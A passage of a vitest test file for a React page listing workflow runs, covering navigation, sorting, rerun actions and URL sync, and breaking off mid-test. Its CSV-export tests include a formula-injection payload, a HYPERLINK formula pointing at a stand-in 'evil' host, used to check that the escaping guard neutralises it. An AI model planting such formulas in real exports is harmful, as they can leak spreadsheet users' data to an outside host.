import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import i18n from 'i18next';
import { escapeCsvCell } from '@/lib/csvExport';
import { act, cleanup, render, screen, fireEvent, within, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { createMemoryRouter, MemoryRouter, RouterProvider, useLocation, useNavigationType, useSearchParams } from 'react-router';
import type * as ReactRouter from 'react-router';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import type { ReactNode } from 'react';
import { FlowRunKindENUM, RunStatusENUM, RunTriggerENUM } from '@kineticflux/shared-dto/enums/flowRun.enum';
import { PermissionENUM } from '@kineticflux/shared-dto/enums/index';
import * as useListRunsModule from '@/api/runs/useListRuns';
import type { RerunOptionsDTO, RunChainEntryDTO } from '@kineticflux/shared-dto/runs/rerunOptions.dto';
import { client } from '@/api/client';
import { makeAxiosError } from '@/test/makeAxiosError';
import { useAlertStore } from '@/stores/alertStore';
import { LogsPage } from '../LogsPage';
import { rerunAlertFor } from '../rerunFailed';

type RunsQueryResult = ReturnType<typeof useListRunsModule.useListRuns>;

const navigateMock = vi.fn();

vi.mock('react-router', async () => {
  const actual = await vi.importActual<typeof ReactRouter>('react-router');
  return {
    ...actual,
    useNavigate: () => navigateMock,
  };
});

vi.mock('@/auth/useActiveOrgId', () => ({
  useActiveOrgId: () => 'org-1',
}));

// The inline Cancel button is gated on FLOW_EXECUTE (commit dd2bcdd). Grant it so
// the button renders and the row-navigation guard below is actually exercised.
// Mutable so the row-rerun-action permission-gating test can revoke it without
// disturbing every other test in this file (which rely on it being granted).
let grantExecute = true;
vi.mock('@/auth/authStore', () => ({
  useAuthStore: <T,>(sel: (s: { hasPermission: (orgId: string | null, p: PermissionENUM) => boolean }) => T) =>
    sel({ hasPermission: (_orgId, p) => grantExecute && p === PermissionENUM.FLOW_EXECUTE }),
}));

// RowRerunButton (useRun) and the chain badge (fetchRunChain) hit the real
// axios client directly — mock it so no real HTTP call is ever attempted and
// each test controls exactly what the preflight/chain fetch resolves to.
vi.mock('@/api/client', () => ({
  client: {
    get: vi.fn(),
    post: vi.fn(),
    patch: vi.fn(),
    delete: vi.fn(),
  },
}));

const mockRuns = [
  {
    flowRunId: 'run-aaa',
    flowId: 'flow-1',
    organizationId: 'org-1',
    status: RunStatusENUM.SUCCEEDED,
    triggeredBy: RunTriggerENUM.WEBHOOK,
    enqueuedAt: '2026-05-08T14:00:00Z',
    startedAt: '2026-05-08T14:00:01Z',
    finishedAt: '2026-05-08T14:00:05Z',
  },
  {
    flowRunId: 'run-bbb',
    flowId: 'flow-1',
    organizationId: 'org-1',
    status: RunStatusENUM.RUNNING,
    triggeredBy: RunTriggerENUM.WEBHOOK,
    enqueuedAt: '2026-05-08T14:01:00Z',
    startedAt: '2026-05-08T14:01:01Z',
    finishedAt: null,
  },
];

const mockFlow = {
  flowId: 'flow-1',
  organizationId: 'org-1',
  name: 'My Cool Flow',
  description: null,
  icon: null,
  gradient: null,
  isActive: true,
  basedOnTemplateId: null,
  createdAt: null,
  updatedAt: null,
  componentIds: [],
  flowFailureContact: null,
};

// Only `useListRuns` is stubbed — `runsQueryKey` must stay real, because the
// invalidation assertions below compare against the key the page actually uses.
// (A bare `vi.mock(path)` automock would turn it into a mock returning
// `undefined`, which invalidates EVERY query and makes those tests vacuous.)
vi.mock('@/api/runs/useListRuns', async (importOriginal) => ({
  ...(await importOriginal<typeof useListRunsModule>()),
  useListRuns: vi.fn(),
}));

vi.mock('@/api/flows/useListFlows', () => ({
  useListFlows: () => ({ data: [mockFlow], isLoading: false, error: null }),
  flowsQueryKey: (orgId: string) => ['flows', orgId],
}));

const useFlowFilterOptionsMock = vi.fn();
vi.mock('@/api/flows/useFlowFilterOptions', () => ({
  useFlowFilterOptions: (...args: unknown[]) => useFlowFilterOptionsMock(...args),
}));

vi.mock('@/modals/CancelRunModal/CancelRunModal', () => ({
  CancelRunModal: () => null,
}));

// One client per test (recreated in beforeEach) so a test can spy on it —
// e.g. the rerun-all-failed invalidation assertions.
let queryClient: QueryClient;

function wrapper({ children }: { children: ReactNode }) {
  return (
    <MemoryRouter>
      <QueryClientProvider client={queryClient}>{children}</QueryClientProvider>
    </MemoryRouter>
  );
}

/**
 * Renders LogsPage at an arbitrary URL alongside probes for the router state
 * the page writes into (search params, navigation type, pathname) and buttons
 * that perform an IN-PLACE param navigation — i.e. the params change while
 * LogsPage stays mounted, which is exactly what a sidebar/dashboard link click
 * does and what the URL-sync tests need.
 */
function renderPage(initialEntry = '/logs') {
  return render(
    <MemoryRouter initialEntries={[initialEntry]}>
      <QueryClientProvider client={queryClient}>
        <RouterProbe />
        <LogsPage />
      </QueryClientProvider>
    </MemoryRouter>,
  );
}

function RouterProbe() {
  const [params, setParams] = useSearchParams();
  const navigationType = useNavigationType();
  const location = useLocation();
  return (
    <div>
      <span data-testid="probe-params">{params.toString()}</span>
      <span data-testid="probe-navtype">{navigationType}</span>
      <span data-testid="probe-path">{location.pathname}</span>
      <button type="button" onClick={() => setParams(new URLSearchParams('status=FAILED'))}>
        probe-goto-failed
      </button>
      <button type="button" onClick={() => setParams(new URLSearchParams('runId=run-aaa'))}>
        probe-goto-runid
      </button>
    </div>
  );
}

const probeParams = () => screen.getByTestId('probe-params').textContent;
const currentParams = () => new URLSearchParams(probeParams() ?? '');

beforeEach(() => {
  navigateMock.mockReset();
  grantExecute = true;
  queryClient = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  useAlertStore.setState({ alerts: [] });
  vi.mocked(client.get).mockReset();
  vi.mocked(client.post).mockReset();
  vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
    data: mockRuns as unknown as RunsQueryResult['data'],
    isLoading: false,
    isError: false,
    error: null,
  } as RunsQueryResult);
  useFlowFilterOptionsMock.mockReturnValue({
    data: [{ flowId: 'flow-1', name: 'My Cool Flow', deletedAt: null }],
    isLoading: false,
  });
});

describe('escapeCsvCell (web-28-F1 CSV injection guard)', () => {
  it('wraps a plain value in double-quotes', () => {
    expect(escapeCsvCell('hello')).toBe('"hello"');
  });

  it('doubles embedded double-quotes (RFC 4180)', () => {
    expect(escapeCsvCell('say "hi"')).toBe('"say ""hi"""');
  });

  it('prefixes a formula-starting cell with a tab to neutralize injection', () => {
    // Tab prefix is added, then embedded double-quotes are doubled per RFC 4180.
    // Input: =HYPERLINK("http://evil/?data")
    // Safe:  \t=HYPERLINK("http://evil/?data")
    // Quoted: "\t=HYPERLINK(""http://evil/?data"")"
    expect(escapeCsvCell('=HYPERLINK("http://evil/?data")')).toBe('"\t=HYPERLINK(""http://evil/?data"")"');
  });

  it.each([
    ['=formula', '"\t=formula"'],
    ['+1', '"\t+1"'],
    ['-1', '"\t-1"'],
    ['@SUM', '"\t@SUM"'],
  ])('neutralizes leading %s', (input, expected) => {
    expect(escapeCsvCell(input)).toBe(expected);
  });

  it('does not prefix a normal flow name starting with a letter', () => {
    expect(escapeCsvCell('My Flow')).toBe('"My Flow"');
  });
});

describe('LogsPage', () => {
  it('says in the list why a run failed; an older svc does not (web-914-01)', () => {
    const run = (flowRunId: string, status: RunStatusENUM, error?: object) => ({ ...mockRuns[0]!, flowRunId, status, error });
    vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
      data: [
        run('lost', RunStatusENUM.FAILED, { type: 'worker_lost', message: 'raw' }),
        run('step', RunStatusENUM.TIMED_OUT, { type: 'E', message: 'raw', userMessage: 'Check the URL', details: { vertexId: 'v' } }),
        run('old', RunStatusENUM.FAILED),
        run('handled', RunStatusENUM.SUCCEEDED, { type: 'E', message: 'handled by the flow' }),
      ],
      isLoading: false,
      isError: false,
    } as unknown as RunsQueryResult);
    render(<LogsPage />, { wrapper });
    expect(within(screen.getByTestId('run-row-lost')).getByText(/the server that ran it stopped/)).toBeInTheDocument();
    expect(within(screen.getByTestId('run-row-step')).getByText('Check the URL')).toHaveAttribute('title', 'Check the URL');
    expect(screen.getByTestId('run-row-old')).toBeInTheDocument();
    expect(screen.queryByText('handled by the flow')).not.toBeInTheDocument();
  });

  it('a key on a control in a row is for that control (web-049-01, web-050-01)', async () => {
    const user = userEvent.setup();
    render(<LogsPage />, { wrapper });
    const cancel = within(screen.getByTestId('run-row-run-bbb')).getByRole('button', { name: 'Cancel run' });
    const rerun = within(screen.getByTestId('run-row-run-aaa')).getByRole('button', { name: /rerun/i });
    for (const button of [cancel, rerun]) {
      const clicked = vi.fn();
      button.addEventListener('click', clicked);
      button.focus();
      await user.keyboard('{Enter}');
      expect(clicked).toHaveBeenCalledOnce();
    }
    expect(navigateMock).not.toHaveBeenCalled();
    screen.getByTestId('run-row-run-bbb').focus();
    await user.keyboard('{Enter}');
    expect(navigateMock).toHaveBeenCalledWith('/organizations/org-1/runs/run-bbb/inspect');
  });

  it('asks svc for the runs of the chosen flow and status, so older ones are found (web-049-03)', () => {
    const flowId = '6f2c7e1a-7b1d-4e1d-9f2e-2a8b1c4d6e10';
    const at = (url: string) => {
      vi.mocked(useListRunsModule.useListRuns).mockClear();
      const { unmount } = render(<MemoryRouter initialEntries={[url]}><QueryClientProvider client={queryClient}><LogsPage /></QueryClientProvider></MemoryRouter>);
      unmount();
      return vi.mocked(useListRunsModule.useListRuns).mock.calls.at(-1)![2];
    };
    expect(at(`/logs?flowId=${flowId}&status=FAILED`)).toMatchObject({ flowId, status: 'FAILED' });
    // svc takes one status, and refuses what is not the id of a flow.
    expect(at('/logs?flowId=nonsense&status=FAILED,TIMED_OUT')).toMatchObject({ flowId: undefined, status: undefined });
  });

  it('does not say that nothing matches while the runs of another flow are on their way', () => {
    vi.mocked(useListRunsModule.useListRuns).mockReturnValue({ data: [], isLoading: false, isError: false, isPlaceholderData: true } as unknown as RunsQueryResult);
    render(<LogsPage />, { wrapper });
    expect(screen.queryByText(/no runs match/i)).not.toBeInTheDocument();
  });

  it('keeps what is typed before the router has applied the letter before (web-049-02)', async () => {
    const router = createMemoryRouter([{ path: '*', element: <QueryClientProvider client={queryClient}><LogsPage /></QueryClientProvider> }]);
    render(<RouterProvider router={router} />);
    const box = screen.getByRole('searchbox');
    act(() => {
      fireEvent.change(box, { target: { value: 'w' } });
      fireEvent.change(box, { target: { value: 'we' } });
    });
    await waitFor(() => expect(router.state.location.search).toBe('?q=we'));
    expect(box).toHaveValue('we');
  });

  it('navigates to /inspect when a row is clicked', () => {
    render(wrapper({ children: <LogsPage /> }));

    const table = screen.getByRole('table');
    const rows = within(table).getAllByRole('row').slice(1); // skip header
    fireEvent.click(rows[0]!);

    // Default sort is enqueuedAt DESC; run-bbb is newer so it's the first row.
    expect(navigateMock).toHaveBeenCalledWith('/organizations/org-1/runs/run-bbb/inspect');
  });

  // ── bug 1a: flow-name label must link to run-inspect, not the flow editor ──

  it('the flow-name label links to the run-inspect page (not the flow editor)', () => {
    render(wrapper({ children: <LogsPage /> }));

    const table = screen.getByRole('table');
    // Default sort is enqueuedAt DESC; run-bbb is newer so it's the first row.
    const nameLinks = within(table).getAllByRole('link', { name: 'My Cool Flow' });
    expect(nameLinks[0]).toHaveAttribute('href', '/organizations/org-1/runs/run-bbb/inspect');
    expect(nameLinks[1]).toHaveAttribute('href', '/organizations/org-1/runs/run-aaa/inspect');
  });

  it('renders a distinct "open flow in editor" action that links to /flows/:id and does not trigger row navigation', () => {
    render(wrapper({ children: <LogsPage /> }));

    const table = screen.getByRole('table');
    const openInEditorLinks = within(table).getAllByRole('link', { name: /open flow in editor/i });
    expect(openInEditorLinks[0]).toHaveAttribute('href', '/flows/flow-1');

    fireEvent.click(openInEditorLinks[0]!);
    expect(navigateMock).not.toHaveBeenCalled();
  });

  it('hides the "open flow in editor" action when the flow is deleted', () => {
    useFlowFilterOptionsMock.mockReturnValue({
      data: [{ flowId: 'flow-1', name: 'My Cool Flow', deletedAt: '2026-01-01T00:00:00Z' }],
      isLoading: false,
    });

    render(wrapper({ children: <LogsPage /> }));

    const table = screen.getByRole('table');
    expect(within(table).queryByRole('link', { name: /open flow in editor/i })).toBeNull();
  });

  it('inline Cancel button does not trigger row navigation', () => {
    render(wrapper({ children: <LogsPage /> }));

    const table = screen.getByRole('table');
    const cancelButton = within(table).getByRole('button', { name: /cancel run/i });
    fireEvent.click(cancelButton);

    expect(navigateMock).not.toHaveBeenCalled();
  });

  it('does not render the RunDetailPanel aside', () => {
    render(wrapper({ children: <LogsPage /> }));

    // The side panel used to render the "Run details" heading from runs:detail.title
    expect(screen.queryByText('Run details')).toBeNull();
  });

  it('does not render a redundant external-link inspect column', () => {
    render(wrapper({ children: <LogsPage /> }));

    expect(screen.queryByRole('link', { name: /open run snapshot/i })).toBeNull();
  });

  it('renders an ErrorState when the runs query fails (no stuck spinner)', () => {
    vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
      data: undefined,
      isLoading: false,
      isError: true,
      error: new Error('boom'),
    } as unknown as RunsQueryResult);
    render(wrapper({ children: <LogsPage /> }));

    expect(screen.getByText(/failed to load runs/i)).toBeInTheDocument();
    expect(screen.queryByRole('table')).not.toBeInTheDocument();
  });

  it('activates keyboard navigation on data rows (Enter triggers navigate)', () => {
    render(wrapper({ children: <LogsPage /> }));

    const table = screen.getByRole('table');
    const rows = within(table).getAllByRole('row').slice(1);
    fireEvent.keyDown(rows[0]!, { key: 'Enter' });

    expect(navigateMock).toHaveBeenCalledWith('/organizations/org-1/runs/run-bbb/inspect');
  });

  it('shows a visible Actions column header and keeps Export CSV grouped with the run count', () => {
    render(wrapper({ children: <LogsPage /> }));
    const headers = within(screen.getByRole('table')).getAllByRole('columnheader');
    expect(headers[headers.length - 1]).toHaveTextContent('Actions');
    const exportBtn = screen.getByRole('button', { name: /export csv/i });
    const countLabel = screen.getByText(/^\d+ runs?$/i);
    expect(exportBtn.parentElement).toBe(countLabel.parentElement);
    const searchInput = screen.getByRole('searchbox');
    expect(searchInput.closest('[data-slot="control"]')?.parentElement?.querySelector('svg')).toBeTruthy();
  });

  // WEB-XUX-008: sortable headers previously had onClick on a bare <th> with
  // no tabIndex/onKeyDown/role=button and no aria-sort — keyboard/AT users
  // could not sort, and screen readers got no indication which column/direction
  // was active.
  describe('sortable column headers (WEB-XUX-008)', () => {
    it('exposes aria-sort="descending" on the default-sorted column (Created)', () => {
      render(wrapper({ children: <LogsPage /> }));
      const createdHeader = screen.getByRole('columnheader', { name: /created/i });
      expect(createdHeader).toHaveAttribute('aria-sort', 'descending');
    });

    it('exposes aria-sort="none" on columns that are not the active sort', () => {
      render(wrapper({ children: <LogsPage /> }));
      expect(screen.getByRole('columnheader', { name: /status/i })).toHaveAttribute('aria-sort', 'none');
      expect(screen.getByRole('columnheader', { name: /trigger/i })).toHaveAttribute('aria-sort', 'none');
    });

    it('renders each sortable header as a real <button> (keyboard-focusable, Enter/Space activate natively)', () => {
      render(wrapper({ children: <LogsPage /> }));
      expect(screen.getByRole('button', { name: /created/i })).toBeInTheDocument();
      expect(screen.getByRole('button', { name: /status/i })).toBeInTheDocument();
      expect(screen.getByRole('button', { name: /trigger/i })).toBeInTheDocument();
    });

    it('clicking the Created header again flips aria-sort to ascending', () => {
      render(wrapper({ children: <LogsPage /> }));
      // Default is already 'descending' for Created — clicking flips to ascending.
      fireEvent.click(screen.getByRole('button', { name: /created/i }));
      expect(screen.getByRole('columnheader', { name: /created/i })).toHaveAttribute('aria-sort', 'ascending');
    });

    it('clicking a different header switches the active sort column', () => {
      render(wrapper({ children: <LogsPage /> }));
      fireEvent.click(screen.getByRole('button', { name: /status/i }));
      expect(screen.getByRole('columnheader', { name: /status/i })).toHaveAttribute('aria-sort', 'descending');
      expect(screen.getByRole('columnheader', { name: /created/i })).toHaveAttribute('aria-sort', 'none');
    });
  });

  // ── row rerun action (RowRerunButton) ────────────────────────────────────
  describe('row rerun action', () => {
    function mockPreflight(flowRunId: string, overrides: Partial<RerunOptionsDTO> = {}) {
      const rerunOptions: RerunOptionsDTO = {
        rerunnable: true,
        hasOriginalInputs: false,
        flowRequiresInput: false,
        flowRequiresInputOriginal: false,
        versionDiffers: false,
        flowDeleted: false,
        flowPublished: true,
        ...overrides,
      };
      vi.mocked(client.get).mockImplementation((url: string) => {
        if (url === `/organizations/org-1/runs/${flowRunId}`) {
          return Promise.resolve({ data: { flowRunId, rerunOptions } });
        }
        return Promise.reject(new Error(`Unhandled GET ${url}`));
      });
    }

    it('shows the rerun icon only on the terminal row (run-aaa), not the running row (run-bbb)', () => {
      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const rows = within(table).getAllByRole('row').slice(1);
      // Default sort is enqueuedAt DESC: rows[0] = run-bbb (RUNNING), rows[1] = run-aaa (SUCCEEDED).
      expect(within(rows[0]!).queryByRole('button', { name: 'Rerun' })).toBeNull();
      expect(within(rows[1]!).getByRole('button', { name: 'Rerun' })).toBeInTheDocument();
    });

    it('hides the rerun icon when the user lacks FLOW_EXECUTE', () => {
      grantExecute = false;
      render(wrapper({ children: <LogsPage /> }));

      expect(screen.queryByRole('button', { name: 'Rerun' })).toBeNull();
    });

    it('hides the rerun icon when the flow is deleted', () => {
      useFlowFilterOptionsMock.mockReturnValue({
        data: [{ flowId: 'flow-1', name: 'My Cool Flow', deletedAt: '2026-01-01T00:00:00Z' }],
        isLoading: false,
      });
      render(wrapper({ children: <LogsPage /> }));

      expect(screen.queryByRole('button', { name: 'Rerun' })).toBeNull();
    });

    it('hides the rerun icon on a PARTIAL terminal run (partial runs are not rerunnable, spec D-gate)', () => {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: [
          { ...mockRuns[0], kind: FlowRunKindENUM.PARTIAL },
          mockRuns[1],
        ] as unknown as RunsQueryResult['data'],
        isLoading: false,
        isError: false,
        error: null,
      } as RunsQueryResult);

      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const rows = within(table).getAllByRole('row').slice(1);
      // Default sort is enqueuedAt DESC: rows[0] = run-bbb (RUNNING, not terminal — already hidden),
      // rows[1] = run-aaa (SUCCEEDED but now PARTIAL — must ALSO be hidden).
      expect(within(rows[1]!).queryByRole('button', { name: 'Rerun' })).toBeNull();
    });

    it('does not fetch the run detail until the icon is clicked (lazy preflight)', () => {
      render(wrapper({ children: <LogsPage /> }));
      expect(client.get).not.toHaveBeenCalled();
    });

    it('clicking the icon lazily fetches the run detail and opens the menu with the derived actions', async () => {
      mockPreflight('run-aaa', { hasOriginalInputs: true, flowRequiresInput: false });
      const user = userEvent.setup();
      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const rows = within(table).getAllByRole('row').slice(1);
      await user.click(within(rows[1]!).getByRole('button', { name: 'Rerun' }));

      await waitFor(() => expect(client.get).toHaveBeenCalledWith('/organizations/org-1/runs/run-aaa'));
      expect(await within(rows[1]!).findByRole('button', { name: /re-run with original input/i })).toBeInTheDocument();
      expect(within(rows[1]!).getByRole('button', { name: /more rerun options/i })).toBeInTheDocument();
    });

    it('clicking the icon does not trigger row navigation (stopPropagation)', async () => {
      mockPreflight('run-aaa');
      const user = userEvent.setup();
      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const rows = within(table).getAllByRole('row').slice(1);
      await user.click(within(rows[1]!).getByRole('button', { name: 'Rerun' }));

      expect(navigateMock).not.toHaveBeenCalled();
    });
  });

  // ── chain badge ────────────────────────────────────────────────────────────
  describe('chain badge', () => {
    const chainedRuns = [
      ...mockRuns,
      {
        flowRunId: 'run-ccc',
        flowId: 'flow-1',
        organizationId: 'org-1',
        status: RunStatusENUM.SUCCEEDED,
        triggeredBy: RunTriggerENUM.MANUAL_RERUN,
        enqueuedAt: '2026-05-08T14:02:00Z',
        startedAt: '2026-05-08T14:02:01Z',
        finishedAt: '2026-05-08T14:02:05Z',
        chainCount: 3,
      },
    ];

    beforeEach(() => {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: chainedRuns as unknown as RunsQueryResult['data'],
        isLoading: false,
        isError: false,
        error: null,
      } as RunsQueryResult);
    });

    it('renders the chain badge only on the row with chainCount > 1', () => {
      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const rows = within(table).getAllByRole('row').slice(1);
      // Default sort desc: rows[0] = run-ccc (chainCount 3), rows[1] = run-bbb, rows[2] = run-aaa.
      expect(within(rows[0]!).getByRole('button', { name: /view rerun chain/i })).toBeInTheDocument();
      expect(within(rows[1]!).queryByRole('button', { name: /view rerun chain/i })).toBeNull();
      expect(within(rows[2]!).queryByRole('button', { name: /view rerun chain/i })).toBeNull();
    });

    it('does not prefetch the chain for any row on initial render', () => {
      render(wrapper({ children: <LogsPage /> }));
      expect(client.get).not.toHaveBeenCalled();
    });

    it('clicking the badge fetches the chain and navigates to the newest (last) entry, not the row itself', async () => {
      vi.mocked(client.get).mockImplementation((url: string) => {
        if (url === '/organizations/org-1/runs/run-ccc/chain') {
          const entries: Partial<RunChainEntryDTO>[] = [
            { flowRunId: 'run-a-orig', status: RunStatusENUM.SUCCEEDED, enqueuedAt: new Date('2026-05-08T13:00:00Z') },
            { flowRunId: 'run-ccc', status: RunStatusENUM.SUCCEEDED, enqueuedAt: new Date('2026-05-08T14:02:00Z') },
            { flowRunId: 'run-ddd', status: RunStatusENUM.SUCCEEDED, enqueuedAt: new Date('2026-05-08T15:00:00Z') },
          ];
          return Promise.resolve({ data: entries });
        }
        return Promise.reject(new Error(`Unhandled GET ${url}`));
      });

      const user = userEvent.setup();
      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const rows = within(table).getAllByRole('row').slice(1);
      await user.click(within(rows[0]!).getByRole('button', { name: /view rerun chain/i }));

      await waitFor(() => expect(client.get).toHaveBeenCalledWith('/organizations/org-1/runs/run-ccc/chain'));
      await waitFor(() => expect(navigateMock).toHaveBeenCalledWith('/organizations/org-1/runs/run-ddd/inspect'));
      // Exactly once — proves the click never bubbled to the row's own
      // navigate-to-self handler (stopPropagation).
      expect(navigateMock).toHaveBeenCalledTimes(1);
    });
  });

  // ── AUTODIAG Task 8: diagnosis indicator ─────────────────────────────────
  describe('diagnosis indicator', () => {
    const runsWithDiagnosis = [
      { ...mockRuns[0], hasDiagnosis: false },
      { ...mockRuns[1], hasDiagnosis: true },
    ];

    beforeEach(() => {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: runsWithDiagnosis as unknown as RunsQueryResult['data'],
        isLoading: false,
        isError: false,
        error: null,
      } as RunsQueryResult);
    });

    it('renders the diagnosis icon only for the row with hasDiagnosis, linking to the run inspect page', () => {
      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const links = within(table).getAllByRole('link', { name: /ai diagnosis/i });
      // Default sort desc: rows[0] = run-bbb (hasDiagnosis: true), rows[1] = run-aaa (hasDiagnosis: false).
      expect(links).toHaveLength(1);
      expect(links[0]).toHaveAttribute('href', '/organizations/org-1/runs/run-bbb/inspect');
    });

    it('does not render the diagnosis icon on rows without hasDiagnosis', () => {
      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const rows = within(table).getAllByRole('row').slice(1);
      expect(within(rows[1]!).queryByRole('link', { name: /ai diagnosis/i })).toBeNull();
    });

    it('clicking the diagnosis icon does not trigger row navigation (stopPropagation)', () => {
      render(wrapper({ children: <LogsPage /> }));

      const table = screen.getByRole('table');
      const link = within(table).getByRole('link', { name: /ai diagnosis/i });
      fireEvent.click(link);

      expect(navigateMock).not.toHaveBeenCalled();
    });
  });

  // ── WEB-BUG-021: dashboard AlertRow deep-links to /logs?runId=<id>, but
  // this page only ever read `q` — the alert click landed on the unfiltered
  // list. LogsPage must accept `runId` as an alias that seeds the same
  // search/filter the `q` param drives (which already matches flowRunId).
  describe('deep-link params (WEB-BUG-021)', () => {
    it('filters to the matching run when navigated with ?runId=<flowRunId>', () => {
      render(
        <MemoryRouter initialEntries={['/logs?runId=run-bbb']}>
          <QueryClientProvider client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}>
            <LogsPage />
          </QueryClientProvider>
        </MemoryRouter>,
      );

      const table = screen.getByRole('table');
      const rows = within(table).getAllByRole('row').slice(1);
      expect(rows).toHaveLength(1);
      expect(within(rows[0]!).getByText(/My Cool Flow/)).toBeInTheDocument();
    });

    it('seeds the visible search box from ?runId=<flowRunId>', () => {
      render(
        <MemoryRouter initialEntries={['/logs?runId=run-bbb']}>
          <QueryClientProvider client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}>
            <LogsPage />
          </QueryClientProvider>
        </MemoryRouter>,
      );

      const searchInput = screen.getByRole('searchbox');
      expect(searchInput).toHaveValue('run-bbb');
    });
  });

  // ── URL ⇄ state sync ─────────────────────────────────────────────────────
  // The sync used to be one-directional (state → params) while still listing
  // `searchParams` in its deps, so params arriving while the page was already
  // mounted were immediately overwritten from stale state.
  describe('URL ⇄ state sync', () => {
    it('writes the active filters into the URL', async () => {
      const user = userEvent.setup();
      renderPage();

      // Sort first: the header lives inside the table, which the status filter
      // below empties out (no mock run is FAILED).
      await user.click(screen.getByRole('button', { name: /^status$/i }));
      await waitFor(() => expect(currentParams().get('sortKey')).toBe('status'));
      expect(currentParams().get('sortDir')).toBe('desc');

      await user.click(screen.getByRole('button', { name: 'Error' }));
      await waitFor(() => expect(currentParams().get('status')).toBe('FAILED'));

      await user.selectOptions(screen.getByDisplayValue('All triggers'), RunTriggerENUM.WEBHOOK);
      await waitFor(() => expect(currentParams().get('trigger')).toBe('WEBHOOK'));

      await user.selectOptions(screen.getByDisplayValue('All flows'), 'flow-1');
      await waitFor(() => expect(currentParams().get('flowId')).toBe('flow-1'));

      await user.type(screen.getByRole('searchbox'), 'cool');
      await waitFor(() => expect(currentParams().get('q')).toBe('cool'));
    });

    it('removes every managed param when the filters are cleared', async () => {
      const user = userEvent.setup();
      renderPage('/logs?status=FAILED&trigger=WEBHOOK&flowId=flow-1&q=cool');

      await waitFor(() => expect(currentParams().get('status')).toBe('FAILED'));
      await user.click(screen.getByRole('button', { name: /clear/i }));

      await waitFor(() => expect(probeParams()).toBe(''));
    });

    it('leaves the URL untouched when nothing is filtered (no redundant write)', () => {
      renderPage();

      expect(probeParams()).toBe('');
      // A write would have replaced the entry and flipped this away from the
      // initial POP — the "only write when the string actually changed" guard.
      expect(screen.getByTestId('probe-navtype')).toHaveTextContent('POP');
    });

    it('writes with replace so filter changes do not stack history entries', async () => {
      const user = userEvent.setup();
      renderPage();

      await user.click(screen.getByRole('button', { name: 'Error' }));

      await waitFor(() => expect(screen.getByTestId('probe-navtype')).toHaveTextContent('REPLACE'));
    });

    it('consumes the ?runId alias into the canonical ?q on a fresh mount', async () => {
      renderPage('/logs?runId=run-bbb');

      await waitFor(() => expect(probeParams()).toBe('q=run-bbb'));
      expect(screen.getByRole('searchbox')).toHaveValue('run-bbb');
    });

    it('drops URL params that are not valid enum/literal values', async () => {
      renderPage('/logs?status=NOPE&trigger=NOPE&sortKey=NOPE&sortDir=NOPE');

      await waitFor(() => expect(probeParams()).toBe(''));
    });

    it('applies ?status=FAILED that arrives while the page is already mounted', async () => {
      const user = userEvent.setup();
      renderPage();

      await user.click(screen.getByRole('button', { name: 'probe-goto-failed' }));

      // The incoming param must survive (not be deleted by a write-back from
      // the page's stale state) AND actually drive the filter.
      await waitFor(() => expect(probeParams()).toBe('status=FAILED'));
      expect(screen.getByRole('button', { name: 'Error' })).toHaveAttribute('aria-pressed', 'true');
      // mockRuns holds one SUCCEEDED and one RUNNING run — neither is FAILED.
      expect(screen.getByText(/no runs match/i)).toBeInTheDocument();
    });

    it('applies a ?runId alias that arrives while the page is already mounted', async () => {
      const user = userEvent.setup();
      renderPage();

      await user.click(screen.getByRole('button', { name: 'probe-goto-runid' }));

      await waitFor(() => expect(screen.getByRole('searchbox')).toHaveValue('run-aaa'));
      await waitFor(() => expect(probeParams()).toBe('q=run-aaa'));
      const rows = within(screen.getByRole('table')).getAllByRole('row').slice(1);
      expect(rows).toHaveLength(1);
    });

    it('lets an incoming navigation replace filters the user had set (params are the newer intent)', async () => {
      const user = userEvent.setup();
      renderPage();

      await user.type(screen.getByRole('searchbox'), 'cool');
      await waitFor(() => expect(probeParams()).toBe('q=cool'));

      await user.click(screen.getByRole('button', { name: 'probe-goto-failed' }));

      await waitFor(() => expect(screen.getByRole('searchbox')).toHaveValue(''));
      expect(probeParams()).toBe('status=FAILED');
    });
  });

  // ── rerun all failed ─────────────────────────────────────────────────────
  describe('rerun all failed', () => {
    const alerts = () => useAlertStore.getState().alerts;

    beforeEach(() => {
      const run = (flowRunId: string, status: RunStatusENUM, more: object = {}) => ({ ...mockRuns[0]!, flowRunId, status, ...more });
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: [
          run('failed', RunStatusENUM.FAILED),
          run('late', RunStatusENUM.TIMED_OUT, { enqueuedAt: '2026-05-08T15:00:00Z' }),
          run('cancelled', RunStatusENUM.CANCELLED),
          run('good', RunStatusENUM.SUCCEEDED),
          run('step', RunStatusENUM.FAILED, { kind: FlowRunKindENUM.PARTIAL }),
          run('other', RunStatusENUM.FAILED, { flowId: 'flow-2' }),
        ],
        isLoading: false,
        isError: false,
      } as unknown as RunsQueryResult);
    });

    async function confirmRerun(user: ReturnType<typeof userEvent.setup>) {
      await user.click(screen.getByRole('button', { name: /rerun all failed/i }));
      await user.click(within(await screen.findByRole('dialog')).getByRole('button', { name: 'Rerun' }));
    }

    async function pickFlowFilter(user: ReturnType<typeof userEvent.setup>) {
      await user.selectOptions(screen.getByDisplayValue('All flows'), 'flow-1');
    }

    it('is hidden until a flow filter is active', async () => {
      const user = userEvent.setup();
      renderPage();

      expect(screen.queryByRole('button', { name: /rerun all failed/i })).toBeNull();
      await pickFlowFilter(user);
